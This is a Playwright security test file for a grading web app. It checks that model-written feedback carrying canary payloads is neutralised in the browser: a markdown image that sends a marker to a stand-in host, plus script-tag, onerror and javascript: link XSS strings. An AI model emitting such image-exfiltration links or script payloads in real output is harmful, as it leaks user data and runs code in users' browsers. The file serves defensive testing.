/**
 * T-09 and T-10, browser layer only (C07 in the browser, CSP from §10).
 *
 * The production build is served with the §10 headers. Every /api call is
 * answered in the browser with a signed-in student whose RELEASED feedback
 * contains the plan's canaries, as if they had been written straight into the
 * database past D's server-side filter. Each test attaches its evidence as an
 * annotation, which tests/verification/ records in the report.
 * Canaries are harmless markers only (CLAUDE.md).
 */
import { expect, test, type Page, type TestInfo } from "@playwright/test";

const COURSE = "00000000-0000-4000-8000-00000000c0c1";
const ASSIGNMENT = "00000000-0000-4000-8000-00000000a0a1";
const CRITERION = "00000000-0000-4000-8000-00000000b0b1";

export const T09_FEEDBACK = "See this chart: ![x](https://canary.example/?d=CANARY-T09-4e2f)";
export const T10_FEEDBACK =
  'CANARY-T10-a1b2 <script>window.CANARY_T10=1</script> <img src=x onerror="window.CANARY_T10=1"> [click](javascript:window.CANARY_T10=1)';

/** Answers /api like the real backend would, with the given feedback in a released grade. */
async function stubApi(page: Page, feedback: string) {
  await page.route("**/api/**", async (route) => {
    const path = new URL(route.request().url()).pathname;
    const json = (body: unknown, status = 200) =>
      route.fulfill({ status, contentType: "application/json", body: JSON.stringify(body) });
    if (path === "/api/me") return json({ id: "u-student", display_name: "Synthetic Student", role: "student" });
    if (path === "/api/courses") return json([{ id: COURSE, code: "SEC-101", title: "Synthetic Course", role: "student" }]);
    if (path === `/api/courses/${COURSE}/controls`)
      return json({ course_id: COURSE, agents_paused: false, paused_by: null, paused_at: null, reason: null });
    if (path === `/api/courses/${COURSE}/assignments`)
      return json([{ id: ASSIGNMENT, course_id: COURSE, title: "Synthetic assignment", status: "published", due_at: "2026-12-01T12:00:00Z" }]);
    if (path === `/api/assignments/${ASSIGNMENT}/my-submission`)
      return json({
        id: "s-1",
        submitted_at: "2026-11-30T10:00:00Z",
        body_text: "Synthetic answer.",
        objective_answers: {},
        file_name: null,
        grade: {
          total: 2,
          max_total: 4,
          released_at: "2026-12-01T09:00:00Z",
          criteria: [{ criterion_id: CRITERION, label: "Q1", kind: "open", max_points: 4, score: 2, feedback }],
        },
      });
    return json({ error: "not_found" }, 404);
  });
}

/** Records CSP violations reported by the browser (none expected: no inline scripts or styles). */
async function recordCspViolations(page: Page) {
  await page.addInitScript(() => {
    (window as unknown as { __csp: string[] }).__csp = [];
    document.addEventListener("securitypolicyviolation", (e) => {
      (window as unknown as { __csp: string[] }).__csp.push(`${e.violatedDirective} ${e.blockedURI}`);
    });
  });
}

function attach(info: TestInfo, evidence: Record<string, unknown>) {
  info.annotations.push({ type: "evidence", description: JSON.stringify(evidence) });
}

async function openGrades(page: Page) {
  const response = await page.goto(`/courses/${COURSE}/grades`);
  await expect(page.getByRole("heading", { name: "Grade: 2 / 4" })).toBeVisible();
  return response!;
}

test("T-09: an image in model-written feedback is never requested, even past the server filter", async ({ page }, info) => {
  const requests: string[] = [];
  page.on("request", (r) => requests.push(r.url()));
  await recordCspViolations(page);
  await stubApi(page, T09_FEEDBACK);
  const response = await openGrades(page);

  const canaryRequests = requests.filter((u) => u.includes("canary.example"));
  const imgs = await page.locator('img[src*="canary.example"]').count();
  const csp = response.headers()["content-security-policy"] ?? "";
  const violations = await page.evaluate(() => (window as unknown as { __csp: string[] }).__csp);
  attach(info, { canary_requests: canaryRequests.length, canary_imgs: imgs, csp_img_src_self: csp.includes("img-src 'self' data:"), csp_violations: violations.length });

  await expect(page.getByText("[image removed: x]")).toBeVisible();
  expect(imgs).toBe(0);
  expect(canaryRequests).toEqual([]);
  expect(csp).toContain("img-src 'self' data:");
  expect(violations).toEqual([]);
});

test("T-10: script, onerror and javascript: links in model text never run, under the §10 CSP", async ({ page }, info) => {
  const errors: string[] = [];
  page.on("pageerror", (e) => errors.push(e.message));
  await recordCspViolations(page);
  await stubApi(page, T10_FEEDBACK);
  const response = await openGrades(page);

  const link = page.locator(".link-removed", { hasText: "click" });
  await expect(link).toBeVisible();
  await link.click();

  const marker = await page.evaluate(() => (window as unknown as { CANARY_T10?: number }).CANARY_T10);
  const scriptsInMain = await page.locator("main script").count();
  const onerror = await page.locator("[onerror]").count();
  const jsLinks = await page.locator('a[href^="javascript:"]').count();
  const csp = response.headers()["content-security-policy"] ?? "";
  const violations = await page.evaluate(() => (window as unknown as { __csp: string[] }).__csp);
  attach(info, {
    canary_t10_set: marker !== undefined,
    scripts_in_main: scriptsInMain,
    onerror_attributes: onerror,
    javascript_links: jsLinks,
    csp_script_src_self: csp.includes("script-src 'self'"),
    csp_violations: violations.length,
    page_errors: errors.length,
  });

  expect(marker).toBeUndefined();
  expect(scriptsInMain).toBe(0);
  expect(onerror).toBe(0);
  expect(jsLinks).toBe(0);
  expect(csp).toContain("script-src 'self'");
  expect(violations).toEqual([]);
  expect(errors).toEqual([]);
});
